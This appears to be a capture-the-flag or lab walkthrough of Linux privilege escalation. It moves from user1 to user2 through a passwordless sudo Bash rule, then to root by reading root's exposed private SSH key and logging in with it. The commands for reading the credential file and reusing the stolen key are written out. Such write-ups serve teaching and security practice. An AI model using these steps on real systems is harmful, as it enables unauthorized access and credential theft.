## Practical Walkthrough — Multi-Stage Escalation (`user1` $\rightarrow$ `user2` $\rightarrow$ `root`)

### Step 1: Lateral Movement (`user1` $\rightarrow$ `user2`)
* **Enumeration:** Checked sudo privileges while logged in as `user1`:
  ```bash
  sudo -l
  ```
* **Vulnerability Identified:** The output revealed `(user2 : user2) NOPASSWD: /bin/bash`, allowing `user1` to spawn a Bash shell as `user2` without a password.
* **Execution:** Switched user context to `user2`:
  ```bash
  sudo -u user2 /bin/bash
  ```
* **Milestone:** Gained access as `user2` and verified read access to `user2`'s home directory (`/home/user2/flag.txt` — `<REDACTED>`).

### Step 2: Post-Lateral Enumeration (`user2` Context)
* **Sudo Vector Exhausted:** Running `sudo -l` as `user2` prompted for a password, ruling out direct sudo abuse.
* **SUID Enumeration:** Scanned the filesystem for SUID binaries:
  ```bash
  find / -perm -4000 -type f 2>/dev/null
  ```
  Only standard system binaries were returned, with no exploitable custom SUID executables.
* **Misconfigured File Permissions:** Further filesystem enumeration revealed weak directory permissions on `/root/.ssh/`, allowing `user2` to read root's private SSH key.

### Step 3: Vertical Privilege Escalation (`user2` $\rightarrow$ `root`)
* **Private Key Extraction:** Read the contents of root's private SSH key:
  ```bash
  cat /root/.ssh/id_rsa
  ```
* **Key Staging on Attack Box (Kali):** Saved the extracted private key locally:
  ```bash
  nano /tmp/root_key
  ```
* **Permission Hardening:** Restricted file permissions to owner-only (`600`), as required by the SSH client:
  ```bash
  chmod 600 /tmp/root_key
  ```
* **Root Login via SSH Identity File:** Authenticated directly as `root` using the `-i` identity flag:
  ```bash
  ssh -i /tmp/root_key root@<TARGET_IP> -p <PORT>
  ```
* **Milestone:** Achieved full `root` access and verified `/root/flag.txt` (`<REDACTED>`).
